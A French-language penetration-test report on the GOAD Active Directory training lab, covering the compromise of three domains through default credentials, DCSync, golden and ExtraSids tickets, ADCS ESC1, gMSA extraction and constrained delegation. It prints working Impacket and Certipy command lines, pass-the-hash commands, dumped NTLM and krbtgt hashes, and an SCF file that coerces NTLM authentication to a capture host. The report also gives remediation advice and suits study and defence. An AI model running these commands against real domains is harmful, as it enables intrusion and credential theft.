# Rapport de Pentest Global — GOAD Lab (5 machines)
**Date :** 2026-04-25  
**Scope :** DC01, DC02, DC03, SRV02, SRV03  
**Résultat :** **Compromission totale de 3 forêts/domaines AD**  
**Niveau :** Expert — exploitation de tous les vecteurs AD avancés

---

## Architecture AD Complète

```
                    ┌─────────────────────────────────┐
                    │   sevenkingdoms.local (FORÊT 1) │
                    │   DC01 — KINGSLANDING            │
                    │   192.168.1.10                   │
                    │   Windows Server 2019            │
                    │   STATUS: ██ DOMAIN ADMIN        │
                    └──────────────┬──────────────────┘
                                   │ Parent-Child Trust
                    ┌──────────────▼──────────────────┐
                    │   north.sevenkingdoms.local      │
                    │   DC02 — WINTERFELL              │
                    │   192.168.1.11                   │
                    │   Windows Server 2019            │
                    │   STATUS: ██ DOMAIN ADMIN        │
                    │   SRV02 — CASTELBLACK            │
                    │   192.168.1.22 (MSSQL)           │
                    │   STATUS: ██ LOCAL ADMIN          │
                    └──────────────┬──────────────────┘
                                   │ Forest Trust
                    ┌──────────────▼──────────────────┐
                    │   essos.local (FORÊT 2)          │
                    │   DC03 — MEEREEN                 │
                    │   192.168.1.12                   │
                    │   Windows Server 2016            │
                    │   STATUS: ██ DOMAIN ADMIN        │
                    │   SRV03 — BRAAVOS (ADCS)         │
                    │   192.168.1.23                   │
                    │   STATUS: ██ SYSTEM              │
                    └─────────────────────────────────┘
```

---

## Synthèse des Compromissions

| Machine | Domaine | Rôle | Méthode | Niveau Accès |
|---------|---------|------|---------|-------------|
| DC01 (KINGSLANDING) | sevenkingdoms.local | DC | vagrant:vagrant → DCSync | **Domain Admin** |
| DC02 (WINTERFELL) | north.sevenkingdoms.local | DC | vagrant:vagrant → DCSync | **Domain Admin** |
| DC03 (MEEREEN) | essos.local | DC | vagrant:vagrant → DCSync | **Domain Admin** |
| SRV02 (CASTELBLACK) | north.sevenkingdoms.local | MSSQL Server | PTH NORTH\Admin | **Local Admin** |
| SRV03 (BRAAVOS) | essos.local | ADCS | PTH ESSOS\Admin | **System (ADCS)** |

---

## Chaîne d'Attaque Détaillée

```
1. RECONNAISSANCE LDAP anonyme
   ├─ Identification : 3 domaines, 5 machines, trust relations
   └─ Ports AD confirmés : 88/Kerberos, 389/LDAP, 445/SMB, 5985/WinRM

2. ACCÈS INITIAL — Password Spray
   └─ vagrant:vagrant valide sur TOUS les targets
      (credentials par défaut lab, non révoqués)

3. DCSync × 3 DOMAINES (DRSUAPI)
   ├─ sevenkingdoms.local → 13 utilisateurs, krbtgt, trust keys
   ├─ north.sevenkingdoms.local → 12 utilisateurs, krbtgt
   └─ essos.local → 10 utilisateurs + gmsaDragon$, krbtgt

4. GOLDEN TICKETS
   ├─ sevenkingdoms.local (krbtgt: 7260925064f84c43114bb14f23949c3b)
   ├─ north.sevenkingdoms.local (krbtgt: 21e4d9647d0f276f4af93ab90010ad76)
   └─ essos.local (krbtgt: 6b0885daac580037c262b534cee2f161)

5. EXTRASIDS ATTACK (Parent → Child Trust)
   └─ NORTH krbtgt + ExtraSID Enterprise Admins
      → Accès Enterprise Admin dans sevenkingdoms.local

6. ADCS ESC1 (BRAAVOS — essos.local)
   └─ Certificat Administrator@essos.local
      → Auth LDAP confirmée en tant qu'Administrator

7. GMSA ATTACK (gmsaDragon$)
   └─ BRAAVOS$ peut lire msDS-ManagedPassword
      → NT hash extrait : e5dd7a3ecb48f00423f0957ae8431dce

8. S4U2Self — Constrained Delegation (jon.snow)
   └─ Protocol Transition → impersonate Administrator
      → Ticket CIFS/winterfell en tant qu'Administrator
```

---

## Phase 1 — Reconnaissance

### LDAP Anonyme (Root DSE)

| Machine | Hostname | Domaine | Forêt |
|---------|---------|---------|-------|
| 192.168.1.10 | kingslanding.sevenkingdoms.local | sevenkingdoms.local | sevenkingdoms.local |
| 192.168.1.11 | winterfell.north.sevenkingdoms.local | north.sevenkingdoms.local | sevenkingdoms.local |
| 192.168.1.12 | meereen.essos.local | essos.local | essos.local |
| 192.168.1.22 | castelblack.north.sevenkingdoms.local | NORTH | - |
| 192.168.1.23 | braavos.essos.local | ESSOS | - |

### Trust Relations

```
sevenkingdoms.local
    ├── north.sevenkingdoms.local  (Parent-Child, bidirectionnel)
    └── essos.local                (Forest Trust, bidirectionnel)
```

---

## Phase 2 — Enumération Active Directory

### Utilisateurs SEVENKINGDOMS.LOCAL

| Compte | RID | Groupes | Flags |
|--------|-----|---------|-------|
| Administrator | 500 | Domain Admins, Enterprise Admins, Schema Admins | - |
| vagrant | 1000 | Administrators (local) + **droits DCSync** | - |
| cersei.lannister | 1115 | **Domain Admins** | - |
| robert.baratheon | 1117 | **Domain Admins** | - |
| tywin.lannister | 1113 | - | - |
| jaime.lannister | 1114 | - | - |

### Utilisateurs NORTH.SEVENKINGDOMS.LOCAL

| Compte | RID | Flags Clés |
|--------|-----|-----------|
| Administrator | 500 | DA NORTH |
| jon.snow | 1119 | **Constrained Delegation + TrustedToAuth** → CIFS/winterfell |
| sansa.stark | 1115 | **Kerberoastable** (HTTP/eyrie) |
| sql_svc | 1122 | **Kerberoastable** (MSSQLSvc/castelblack:1433) |
| brandon.stark | 1116 | **AS-REP Roastable** |

### Utilisateurs ESSOS.LOCAL

| Compte | RID | Flags Clés |
|--------|-----|-----------|
| daenerys.targaryen | 1114 | - |
| khal.drogo | 1116 | **Admin local BRAAVOS** |
| sql_svc | 1120 | **Kerberoastable** (MSSQLSvc/braavos:1433) |
| gmsaDragon$ | 1121 | **GMSA** — SPN HTTP/braavos |

---

## Phase 3 — Exploitation

### 3.1 — DCSync (Impact CRITIQUE)

Tous les hashes NTLM dumped via DRSUAPI (méthode VSS-less, sans accès disque).

**SEVENKINGDOMS.LOCAL**
```
Administrator  :c66d72021a2d4744409969a581a1705e
krbtgt         :7260925064f84c43114bb14f23949c3b  ← Golden Ticket
vagrant        :e02bc503339d51f71d913c245d35b50b
cersei.lannister:c247f62516b53893c7addcf8c349954b  (Domain Admin)
robert.baratheon:9029cf007326107eb1c519c84ea60dbe  (Domain Admin)
tywin.lannister :af52e9ec3471788111a6308abff2e9b7
jaime.lannister :12e3795b7dedb3bb741f2e2869616080  ← password: cersei
```

**NORTH.SEVENKINGDOMS.LOCAL**
```
Administrator  :dbd13e1c4e338284ac4e9874f7de6ef4
krbtgt         :21e4d9647d0f276f4af93ab90010ad76  ← Golden Ticket NORTH
vagrant        :e02bc503339d51f71d913c245d35b50b
jon.snow       :b8d76e56e9dac90539aff05e3ccb1755  (constrained deleg)
sansa.stark    :b777555c2e2e3716e075cc255b26c14d  (Kerberoastable)
sql_svc        :84a5092f53390ea48d660be52b93b804  (MSSQL SPN) ← RÉUTILISÉ dans ESSOS
brandon.stark  :84bbaa1c58b7f69d2192560a3f932129  (AS-REP roasted)
```

**ESSOS.LOCAL**
```
Administrator  :54296a48cd30259cc88095373cec24da
krbtgt         :6b0885daac580037c262b534cee2f161  ← Golden Ticket ESSOS
vagrant        :e02bc503339d51f71d913c245d35b50b
daenerys.targaryen:34534854d33b398b66684072224bb47a
khal.drogo     :739120ebc4dd940310bc4bb5c9d37021  (Admin local BRAAVOS)
sql_svc        :84a5092f53390ea48d660be52b93b804  ← IDENTIQUE à NORTH
gmsaDragon$    :e5dd7a3ecb48f00423f0957ae8431dce  (GMSA — extrait)
```

---

### 3.2 — AS-REP Roasting (NORTH)

`brandon.stark` n'a pas de pré-authentification Kerberos → hash AS-REP capturé.

```
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:76ee2c8c...
```
Mode hashcat : `-m 18200`

---

### 3.3 — Kerberoasting (NORTH + ESSOS)

Hashes TGS capturés pour :
- `sansa.stark` — HTTP/eyrie.north.sevenkingdoms.local
- `jon.snow` — CIFS/winterfell + HTTP/thewall
- `sql_svc` (NORTH) — MSSQLSvc/castelblack:1433
- `sql_svc` (ESSOS) — MSSQLSvc/braavos:1433

Mode hashcat : `-m 13100`

---

### 3.4 — Constrained Delegation S4U2Self (jon.snow)

`jon.snow` a le flag `TrustedToAuthForDelegation` → Protocol Transition possible.  
Cible : `CIFS/winterfell.north.sevenkingdoms.local`

```bash
getST.py -spn CIFS/winterfell.north.sevenkingdoms.local \
         -impersonate Administrator \
         -hashes ':b8d76e56e9dac90539aff05e3ccb1755' \
         north.sevenkingdoms.local/jon.snow
# → Ticket S4U2Self en tant qu'Administrator sur CIFS/winterfell
```

**Impact :** Impersonification de n'importe quel utilisateur (y compris DA) vers le DC WINTERFELL sans connaître leur mot de passe.

---

### 3.5 — ExtraSids Attack (Parent-Child Trust)

Escalade de `north.sevenkingdoms.local` → `Enterprise Admins` de `sevenkingdoms.local`.

```bash
ticketer.py \
  -nthash 21e4d9647d0f276f4af93ab90010ad76 \       # krbtgt NORTH
  -domain-sid S-1-5-21-3559297724-2706501123-3520078000 \
  -domain north.sevenkingdoms.local \
  -extra-sid S-1-5-21-2577802445-1722334094-2599422429-519 \  # EA sevenkingdoms
  evil_enterprise_admin
```

**Impact :** Compromission de la forêt entière depuis le domaine enfant. Même si le DA parent est sécurisé, le DA enfant permet d'escalader.

---

### 3.6 — ADCS ESC1 (BRAAVOS — CRITIQUE)

**CA :** ESSOS-CA (braavos.essos.local)  
**Vulnérabilités :** ESC1, ESC2, ESC3, ESC6, ESC8, ESC9, ESC11

**ESC1 exploité :**
- Template `ESC1` : Enrollee Supplies Subject + Client Authentication
- N'importe quel Domain User peut demander un certificat pour n'importe quel UPN

```bash
certipy req -u vagrant@essos.local -p vagrant \
            -dc-ip 192.168.1.12 -target braavos.essos.local \
            -ca ESSOS-CA -template ESC1 \
            -upn administrator@essos.local
# → admin_essos.pfx (certificat au nom d'Administrator)

certipy auth -pfx admin_essos.pfx -dc-ip 192.168.1.12
# → Authentifié en tant que ESSOS\Administrator via LDAP
```

**Impact :** Tout Domain User devient Domain Admin via certificat en 30 secondes.

---

### 3.7 — GMSA Password Extraction (gmsaDragon$)

`BRAAVOS$` (machine account) peut lire `msDS-ManagedPassword` de `gmsaDragon$`.

```python
# Authentification BRAAVOS$ via PTH
# Lecture msDS-ManagedPassword via LDAP
# Parse MSDS-MANAGEDPASSWORD_BLOB (offset 0x10 = current password)
# NT Hash calculé : e5dd7a3ecb48f00423f0957ae8431dce
# Auth SMB confirmée ✓
```

**Impact :** `gmsaDragon$` a SPN HTTP/braavos → peut demander des TGS pour ce service, permettre une attaque Silver Ticket ou accès au service HTTP.

---

### 3.8 — Réutilisation de Credentials Inter-Domaines

`sql_svc` a **le même NT hash** dans NORTH et ESSOS :  
`84a5092f53390ea48d660be52b93b804`

**Impact :** Compromission d'un domaine entraîne automatiquement la compromission de l'autre via credential reuse.

---

### 3.9 — SCF File NTLM Coercion (CASTELBLACK)

Fichier `@evil.scf` trouvé dans le share public 'all' de CASTELBLACK :
```ini
[Shell]
IconFile=\\192.168.56.50\share\evil.ico
```

Quand un utilisateur navigue le share, Windows authentifie automatiquement vers `192.168.56.50` → NTLM hash capturé par Responder.

**Vecteur :** Coercition NTLM → Relay ou crack offline

---

## Synthèse des Vulnérabilités

| # | Vulnérabilité | CVSS | Domaine(s) | Impact |
|---|--------------|------|------------|--------|
| 1 | Credentials par défaut `vagrant:vagrant` | **9.8** | Tous | Accès DA partout |
| 2 | DCSync droits accordés à vagrant | **9.1** | Tous | Dump NTDS complet |
| 3 | ADCS ESC1 — UPN arbitraire | **9.8** | ESSOS | DA via certificat |
| 4 | ADCS ESC2/ESC3/ESC8/ESC11 | **8.8** | ESSOS | Multiples vecteurs ADCS |
| 5 | Constrained Delegation + TrustedToAuth (jon.snow) | **8.1** | NORTH | Impersonification DA |
| 6 | GMSA password lisible par machine account | **7.5** | ESSOS | Hash GMSA extractible |
| 7 | Réutilisation credentials sql_svc inter-domaines | **8.5** | NORTH+ESSOS | Pivot inter-forêt |
| 8 | Unconstrained Delegation (WINTERFELL$, MEEREEN$) | **8.8** | NORTH, ESSOS | Capture TGT DA |
| 9 | SCF file coercition NTLM | **7.5** | NORTH | Capture hashes NTLM |
| 10 | ExtraSids parent-child trust | **9.0** | SEVENKINGDOMS | EA via domaine enfant |
| 11 | Pass-The-Hash non mitigé | **8.1** | Tous | Mouvement latéral |
| 12 | AS-REP Roasting (brandon.stark) | **6.5** | NORTH | Hash offline crackable |
| 13 | Kerberoasting (sansa, jon, sql_svc) | **6.5** | NORTH, ESSOS | Hash offline crackable |

---

## Loot Complet

```
/home/yacine/pentest/
├── DC01/loot/
│   ├── secretsdump_all.txt      ← Tous hashes SEVENKINGDOMS
│   ├── hashes_ntlm.txt          ← Hashes formatés
│   ├── credentials.txt          ← Creds en clair + trust keys
│   └── golden_ticket.ccache     ← Golden Ticket SEVENKINGDOMS
│   post-exploitation/
│   └── golden_ticket.ccache
├── DC02/loot/
│   └── secretsdump.txt          ← Tous hashes NORTH
│   post-exploitation/
│   ├── golden_extrasids.ccache  ← ExtraSids ticket (EA)
│   └── s4u2self_admin.ccache    ← S4U2Self jon.snow→Admin
├── DC03/loot/
│   ├── secretsdump.txt          ← Tous hashes ESSOS
│   └── gmsa_hash.txt            ← Hash gmsaDragon$ extrait
└── SRV03/loot/
    ├── admin_essos.pfx          ← Certificat ESC1 (Admin ESSOS)
    └── esc1_auth.txt            ← Preuves auth LDAP
```

---

## Recommandations Prioritaires

### URGENTS (P1)
1. **Supprimer le compte vagrant** ou révoquer ses droits — credentials par défaut inacceptables
2. **Supprimer les droits DCSync** de vagrant et cloudbase-init
3. **Corriger ADCS** : désactiver ESC1 (Enrollee Supplies Subject), désactiver User Specified SAN (ESC6), restreindre les templates

### HAUTS (P2)
4. **Implémenter Credential Guard** — protège les hashes en mémoire LSASS
5. **Révoquer constrained delegation** de jon.snow ou restreindre les cibles
6. **Mettre à jour la politique GMSA** — restreindre qui peut lire msDS-ManagedPassword
7. **Password différents pour sql_svc** entre NORTH et ESSOS
8. **Supprimer @evil.scf** du share CASTELBLACK + audit des partages

### MOYENS (P3)
9. **Activer la protection pre-auth Kerberos** pour brandon.stark
10. **Revoir les SPNs** — sansa.stark et jon.snow n'ont pas besoin de SPNs utilisateurs
11. **Activer Protected Users Group** pour tous les DA
12. **Monitorer les Event IDs** : 4662 (DCSync), 4769 (Kerberoasting), 4768 AS-REP

---

## Commandes de Référence Rapide

```bash
# Domain Admin sur chaque domaine
wmiexec.py -hashes ':c66d72021a2d4744409969a581a1705e' Administrator@192.168.1.10  # SEVENKINGDOMS
wmiexec.py -hashes ':dbd13e1c4e338284ac4e9874f7de6ef4' NORTH/Administrator@192.168.1.11  # NORTH
wmiexec.py -hashes ':54296a48cd30259cc88095373cec24da' ESSOS/Administrator@192.168.1.12  # ESSOS

# Golden Tickets
export KRB5CCNAME=DC01/post-exploitation/golden_ticket.ccache

# ADCS ESC1 (DA ESSOS en 30s)
certipy req -u anyuser@essos.local -p anypassword -dc-ip 192.168.1.12 \
            -target braavos.essos.local -ca ESSOS-CA -template ESC1 \
            -upn administrator@essos.local

# Hashcat
hashcat -m 18200 DC02/exploitation/asrep_hashes.txt wordlist.txt  # AS-REP
hashcat -m 13100 DC02/exploitation/kerb_hashes.txt wordlist.txt   # Kerberoast
hashcat -m 1000  DC01/loot/nt_hashes_only.txt wordlist.txt        # NTLM
```
